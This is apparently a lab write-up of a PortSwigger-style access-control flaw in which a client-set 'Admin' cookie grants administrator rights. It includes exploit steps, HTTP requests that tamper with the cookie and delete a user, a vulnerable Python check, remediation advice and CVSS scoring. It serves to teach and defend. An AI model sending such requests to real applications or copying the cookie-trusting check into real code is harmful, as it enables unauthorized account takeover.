# Title: User Role Controlled by Request Parameter

# **Description**

The application determines a user's privilege level by reading a client-supplied cookie named `Admin`. When this cookie is set to `true`, the application grants access to administrative functionality without performing any server-side role verification against the user's actual account record.

This is a fundamental access control failure: **authorization decisions must be made server-side based on trusted data** (the authenticated user's role stored in the database or session store). Delegating the privilege decision to a client-controlled value (a cookie) allows any user to self-elevate to administrator by simply modifying their own browser cookie.

Vulnerable server-side logic:

```python
if request.cookies.get("Admin") == "true":
    show_admin_panel()   # ← trusts the client unconditionally
```

Correct pattern:

```python
user = db.get_user(session["user_id"])
if user.role == "admin":
    show_admin_panel()   # ← role checked from server-side session
```

# **Steps to Exploit**

1. Log in with the provided low-privilege credentials. Intercept any authenticated request in Burp Suite.
2. Inspect the `Cookie` header and locate the `Admin=false` cookie.
3. Send the request to Repeater. Change `Admin=false` to `Admin=true`.
4. Navigate to `/admin` with the modified cookie. The application grants full administrator access.
5. Use the admin panel to delete the user `carlos`.

# **Proof of Concept**

**Original Cookie header (low-privilege user):**

```
Cookie: session=abc123...; Admin=false
```

**Modified Cookie header (privilege escalated):**

```
Cookie: session=abc123...; Admin=true
```

**Request to admin panel with modified cookie:**

```
GET /admin HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=abc123...; Admin=true
```

**Response: HTTP 200 OK** — full administrator panel rendered for the low-privilege user.

**Delete action:**

```
GET /admin/delete?username=carlos HTTP/2
Cookie: session=abc123...; Admin=true
```

**Screenshot 1 – Burp Repeater showing the modified `Admin=true` cookie in the request:**

![Request with Admin=true cookie](<images/User role controlled by request parameter.png>)

**Screenshot 2 – HTTP 200 response rendering the Administrator panel:**

![Admin panel response](<images/User role controlled by request parameter-1.png>)

# **Impact**

- Any authenticated user can escalate to full administrator with a single cookie modification.
- Complete access to all admin functionality: user management, data access, system configuration.
- No attacker tooling required — a browser's developer tools or a proxy like Burp are sufficient.
- All users on the platform are at risk: their accounts, data, and privacy are controlled by any attacker who logs in.
- Combined with account registration (if open), unauthenticated attackers can gain admin access in two steps.

# **Mitigation / Remediation**

1. Never use client-supplied values (cookies, headers, hidden form fields) to determine privilege level. Role must be loaded from the server-side session or database on every request.
2. Store the user's role in the **server-side session** (keyed by session ID, not cookie content): `session["role"] = db.get_user(user_id).role`.
3. Remove the `Admin` cookie entirely. If a cookie must carry role information, sign it cryptographically (e.g., with HMAC) so it cannot be tampered with client-side.
4. Implement a centralized authorization middleware that checks the server-side role before every request to a privileged endpoint.
5. Audit all endpoints for client-supplied privilege signals (cookies, URL parameters, headers named `role`, `admin`, `isAdmin`, etc.) and replace them with server-side checks.

# **CVSS Score**

CVSS v3.1 Score: **8.8 (High)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable via a standard HTTP request from any location |
| Attack Complexity | Low | Single cookie value change; requires no special tools or conditions |
| Privileges Required | Low | Requires a valid (non-admin) user account to obtain an initial session cookie |
| User Interaction | None | Entirely attacker-driven |
| Scope | Unchanged | Impact limited to the target application |
| Confidentiality | High | Full admin access exposes all user data and application secrets |
| Integrity | High | Arbitrary user deletion and data modification possible |
| Availability | High | Admin can remove users, content, or disrupt the service |
